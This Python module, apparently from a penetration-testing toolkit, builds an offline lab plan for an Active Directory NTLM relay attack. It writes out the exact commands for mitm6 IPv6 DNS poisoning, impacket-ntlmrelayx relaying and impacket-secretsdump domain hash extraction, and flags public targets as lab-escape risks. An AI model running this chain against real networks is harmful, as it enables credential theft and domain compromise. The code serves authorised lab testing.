"""Offline NTLM relay lab plan: mitm6 + ntlmrelayx + secretsdump (Next up).

This finishes the old ``ad_tools.relay_chain`` stub as a deterministic,
receipt-only plan. The operator supplies the lab interface, target domain,
domain-controller IP and explicit relay targets; h4k renders the exact argv for
each step, the ntlmrelayx target file, per-step cancellation commands and a
receipt-only execution seam. Nothing is started, no packet is sent, no file is
written and no clock, model or socket is touched.

Credential material is never accepted, echoed or stored: the secretsdump step
carries placeholders that the operator replaces only when they explicitly start
the plan on their own lab host. Public IP targets/DCs are flagged as lab-escape
issues (and can be ledgered on the labeled host, scope-enforced by the caller).
"""

from __future__ import annotations

import ipaddress
import re
from typing import Any

from services import wire

LIMITATIONS = (
    "Offline NTLM relay lab planning aid only: interface, domain, DC IP and "
    "targets are supplied by the operator and the result is a deterministic "
    "argv plan. No tool is executed, no process is started, no file is written, "
    "no socket is opened and no clock, model or dataset is touched. Credential "
    "material is never accepted, echoed or stored; secretsdump placeholders are "
    "filled by the operator only when they explicitly start the plan. Ledger "
    "entries flag lab-escape risks (public targets or DC) on the labeled host "
    "only when it is in scope."
)

MAX_TARGETS = 64
DEFAULT_INTERFACE = "eth0"
DEFAULT_TIMEOUT = 600
MAX_TIMEOUT = 3600
MAX_TEXT = 255
VALID_SEVERITIES = ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO")

TARGETS_FILE = "h4k-ntlmrelay-targets.txt"
LOOT_DIR = "h4k-relay-loot"
SECRETS_OUTPUT = "h4k-relay-secrets"

DEFAULT_PORTS = {
    "smb": 445,
    "ldap": 389,
    "ldaps": 636,
    "http": 80,
    "https": 443,
}

_INTERFACE_RE = re.compile(r"^[A-Za-z0-9_.-]{1,15}$")
_DOMAIN_RE = re.compile(
    r"^(?:[a-z0-9_](?:[a-z0-9_-]{0,61}[a-z0-9])?\.)+"
    r"[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$"
)
_HOST_RE = re.compile(
    r"^(?=.{1,253}$)(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)"
    r"(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*$"
)


def _text(value: Any, limit: int = MAX_TEXT) -> str:
    if value is None:
        return ""
    return str(value).strip()[:limit]


def _whole(value: Any, field: str, default: int, minimum: int, maximum: int) -> int:
    if value is None or value == "":
        return default
    if isinstance(value, bool):
        raise ValueError(f"{field} must be an integer")
    try:
        number = float(value)
    except (TypeError, ValueError) as exc:
        raise ValueError(f"{field} must be an integer") from exc
    if not number.is_integer():
        raise ValueError(f"{field} must be an integer")
    integer = int(number)
    if integer < minimum or integer > maximum:
        raise ValueError(f"{field} must be between {minimum} and {maximum}")
    return integer


def _host(raw: Any, field: str) -> str:
    host = _text(raw).lower()
    if not host:
        raise ValueError(f"{field} is required")
    if any(char in host for char in " /\\\t\r\n*,"):
        raise ValueError(f"{field} contains invalid host characters")
    try:
        return ipaddress.ip_address(host).compressed
    except ValueError:
        pass
    if not _HOST_RE.match(host):
        raise ValueError(f"{field} is not a valid IP address or hostname")
    return host


def _authority(host: str, port: int) -> str:
    if ":" in host:
        return f"[{host}]:{port}"
    return f"{host}:{port}"


def _parse_target(item: Any, index: int) -> dict[str, Any]:
    field = f"targets[{index}]"
    if isinstance(item, dict):
        host = _host(item.get("host", item.get("target")), f"{field}.host")
        scheme = _text(item.get("scheme") or "smb", 16).lower()
        port_value = item.get("port")
    elif isinstance(item, str):
        raw = _text(item, 400)
        if not raw:
            raise ValueError(f"{field} is required")
        scheme = "smb"
        rest = raw
        if "://" in raw:
            scheme, rest = raw.split("://", 1)
            scheme = scheme.strip().lower()
        if rest.startswith("["):
            host_part, sep, tail = rest[1:].partition("]")
            if not sep:
                raise ValueError(f"{field} has malformed IPv6 brackets")
            if tail and (not tail.startswith(":") or not tail[1:].isdigit()):
                raise ValueError(f"{field} has an invalid port")
            port_value = int(tail[1:]) if tail else None
            host = _host(host_part, f"{field}.host")
        elif rest.count(":") == 1:
            host_part, port_part = rest.rsplit(":", 1)
            if not port_part.isdigit():
                raise ValueError(f"{field} has an invalid port")
            port_value = int(port_part)
            host = _host(host_part, f"{field}.host")
        else:
            port_value = None
            host = _host(rest, f"{field}.host")
    else:
        raise ValueError(f"{field} must be a string or object")
    if scheme not in DEFAULT_PORTS:
        raise ValueError(
            f"{field}.scheme must be one of {', '.join(sorted(DEFAULT_PORTS))}"
        )
    port = _whole(
        port_value,
        f"{field}.port",
        DEFAULT_PORTS[scheme],
        1,
        65535,
    )
    return {"scheme": scheme, "host": host, "port": port}


def normalize_targets(raw: Any) -> tuple[list[dict[str, Any]], list[str]]:
    """Validate explicit relay targets; returns sorted unique targets + issues."""
    if raw is None:
        raw = []
    if not isinstance(raw, (list, tuple)):
        raise ValueError("targets must be a list")
    if len(raw) > MAX_TARGETS:
        raise ValueError(f"at most {MAX_TARGETS} relay targets are accepted")
    parsed: list[dict[str, Any]] = []
    seen: set[tuple[str, str, int]] = set()
    duplicates = 0
    for index, item in enumerate(raw):
        target = _parse_target(item, index)
        key = (target["scheme"], target["host"], target["port"])
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        parsed.append(target)
    if not parsed:
        raise ValueError("at least one explicit relay target is required")
    parsed.sort(key=lambda row: (row["scheme"], row["host"], row["port"]))
    issues: list[str] = []
    if duplicates:
        issues.append(f"dropped {duplicates} duplicate relay target(s)")
    return parsed, issues


def _public_host(host: str) -> bool:
    try:
        ipaddress.ip_address(host)
    except ValueError:
        return False
    return not wire.is_lab_address(host)


def _validate_domain(value: Any) -> str:
    domain = _text(value).lower()
    if not domain:
        raise ValueError("domain is required")
    try:
        ipaddress.ip_address(domain)
    except ValueError:
        pass
    else:
        raise ValueError("domain must be a DNS domain name, not an IP address")
    if not _DOMAIN_RE.match(domain):
        raise ValueError("domain must be a valid DNS domain name")
    return domain


def _validate_dc_ip(value: Any) -> str:
    raw = _text(value)
    if not raw:
        raise ValueError("dc_ip is required")
    try:
        return ipaddress.ip_address(raw).compressed
    except ValueError as exc:
        raise ValueError("dc_ip must be an IP address") from exc


def _validate_interface(value: Any) -> str:
    interface = _text(value or DEFAULT_INTERFACE, 15)
    if not _INTERFACE_RE.match(interface):
        raise ValueError("interface must be 1-15 letters, digits, '_', '.' or '-'")
    return interface


def analyze(
    interface: Any = DEFAULT_INTERFACE,
    domain: Any = "",
    dc_ip: Any = "",
    targets: Any = None,
    timeout_seconds: Any = DEFAULT_TIMEOUT,
) -> dict[str, Any]:
    """Build the offline relay plan; no tool, socket, file or clock is touched."""
    iface = _validate_interface(interface)
    domain_name = _validate_domain(domain)
    dc_address = _validate_dc_ip(dc_ip)
    plan_targets, target_issues = normalize_targets(targets)
    timeout = _whole(
        timeout_seconds, "timeout_seconds", DEFAULT_TIMEOUT, 1, MAX_TIMEOUT
    )

    issues: list[dict[str, Any]] = []
    for target in plan_targets:
        if _public_host(target["host"]):
            ref = f"{target['scheme']}://{_authority(target['host'], target['port'])}"
            issues.append(
                {
                    "code": "public_target",
                    "ref": ref,
                    "severity": "HIGH",
                    "detail": f"relay target {target['host']} is a public address; "
                    "keep the NTLM relay lab inside owned lab ranges",
                }
            )
    if _public_host(dc_address):
        issues.append(
            {
                "code": "public_dc",
                "ref": dc_address,
                "severity": "HIGH",
                "detail": f"domain controller {dc_address} is a public address; "
                "keep the NTLM relay lab inside owned lab ranges",
            }
        )

    target_lines = [
        f"{target['scheme']}://{_authority(target['host'], target['port'])}"
        for target in plan_targets
    ]
    target_file = {
        "name": TARGETS_FILE,
        "kind": "ntlmrelayx-targets",
        "content": "\n".join(target_lines) + "\n",
        "written": False,
    }

    steps = [
        {
            "id": "mitm6",
            "tool": "mitm6",
            "purpose": "IPv6 DHCPv6/DNS poisoning to steer lab hosts into the relay",
            "argv": ["mitm6", "-i", iface, "-d", domain_name],
            "requires": ["owned lab interface", "IPv6-capable lab segment"],
            "timeout_seconds": timeout,
            "operator_started": True,
            "cancel_signal": "SIGINT",
        },
        {
            "id": "ntlmrelayx",
            "tool": "impacket-ntlmrelayx",
            "purpose": "relay coerced NTLM authentication to the explicit targets",
            "argv": [
                "impacket-ntlmrelayx",
                "-tf",
                TARGETS_FILE,
                "-smb2support",
                "-wh",
                "wpad",
                "-l",
                LOOT_DIR,
            ],
            "requires": [
                "mitm6 running in the lab",
                "operator writes the rendered targets file on the lab host",
            ],
            "targets": len(plan_targets),
            "timeout_seconds": timeout,
            "operator_started": True,
            "cancel_signal": "SIGINT",
        },
        {
            "id": "secretsdump",
            "tool": "impacket-secretsdump",
            "purpose": "post-relay targeted hash extraction for the report",
            "argv": [
                "impacket-secretsdump",
                "-just-dc-ntlm",
                "-outputfile",
                SECRETS_OUTPUT,
                f"{domain_name}/<RELAYED_ACCOUNT>@{dc_address}",
            ],
            "requires": [
                "relayed credential/hash handed over by the operator at run time "
                "(never accepted by this endpoint)"
            ],
            "timeout_seconds": timeout,
            "operator_started": True,
            "cancel_signal": "SIGINT",
        },
    ]

    cancel_commands = [
        "pkill -INT -x mitm6",
        "pkill -INT -f impacket-ntlmrelayx",
        "pkill -INT -f impacket-secretsdump",
    ]
    cancel = {
        "supported": True,
        "operator_triggered": True,
        "steps": [
            {
                "id": step["id"],
                "signal": step["cancel_signal"],
                "command": cancel_commands[index],
            }
            for index, step in enumerate(steps)
        ],
        "commands": cancel_commands,
        "cleanup": [
            "restore DHCPv6/DNS to the lab baseline",
            f"review and remove {TARGETS_FILE} and {LOOT_DIR}/",
        ],
        "reason": "operator can stop any running step immediately and restore the lab",
    }

    execution = {
        "mode": "receipt-only",
        "executed": False,
        "sent": 0,
        "operator_started": False,
        "requires_operator_opt_in": True,
        "note": "Plan only: no tool is started, no packet is sent and no file is "
        "written; the operator explicitly starts each step on the lab host.",
    }

    return {
        "interface": iface,
        "domain": domain_name,
        "dc_ip": dc_address,
        "targets": plan_targets,
        "steps": steps,
        "artifacts": [target_file],
        "cancel": cancel,
        "execution": execution,
        "issues": issues,
        "summary": {
            "steps": len(steps),
            "targets": len(plan_targets),
            "cancel_commands": len(cancel_commands),
            "issues": len(issues),
            "executed": False,
            "sent": 0,
        },
        "target_notes": target_issues,
        "read_only": True,
        "limitations": LIMITATIONS,
        "sandbox": False,
    }


class RelayRunner:
    """Receipt-only execution seam. The shipped runner never starts anything."""

    mode = "receipt-only"

    def start(self, plan: dict[str, Any]) -> dict[str, Any]:
        return {
            "action": "start",
            "mode": self.mode,
            "executed": False,
            "sent": 0,
            "started": 0,
            "steps": [step.get("id") for step in plan.get("steps") or []],
            "reason": "operator opt-in required; offline plan never executes",
        }

    def cancel(self, plan: dict[str, Any]) -> dict[str, Any]:
        return {
            "action": "cancel",
            "mode": self.mode,
            "executed": False,
            "sent": 0,
            "cancelled": False,
            "commands": list((plan.get("cancel") or {}).get("commands") or []),
            "reason": "receipt only; the operator cancels running tools explicitly",
        }


def to_ledger(host: str, result: dict[str, Any]) -> list[dict[str, Any]]:
    """Ledger only lab-escape risks from the supplied plan (scope by caller)."""
    rows: list[dict[str, Any]] = []
    seen: set[str] = set()
    for issue in result.get("issues") or []:
        code = _text(issue.get("code"), 60) or "issue"
        ref = _text(issue.get("ref"), 120)
        name = f"ntlm-relay-plan: {code}: {ref}"[:200]
        if name in seen:
            continue
        seen.add(name)
        severity = issue.get("severity")
        rows.append(
            {
                "host": _text(host, 100) or "127.0.0.1",
                "name": name,
                "severity": severity if severity in VALID_SEVERITIES else "HIGH",
                "cwe": "CWE-294",
                "module": "ntlm-relay-plan",
                "reference": "https://attack.mitre.org/techniques/T1557.001/",
                "detail": _text(issue.get("detail"), 400),
            }
        )
    return rows


def sandbox_result() -> dict[str, Any]:
    """Deterministic canned relay plan for sandbox mode and CI."""
    result = analyze(
        interface="eth0",
        domain="lab.local",
        dc_ip="10.10.10.10",
        targets=["smb://10.10.10.20", "ldaps://10.10.10.10"],
        timeout_seconds=300,
    )
    result["sandbox"] = True
    return result
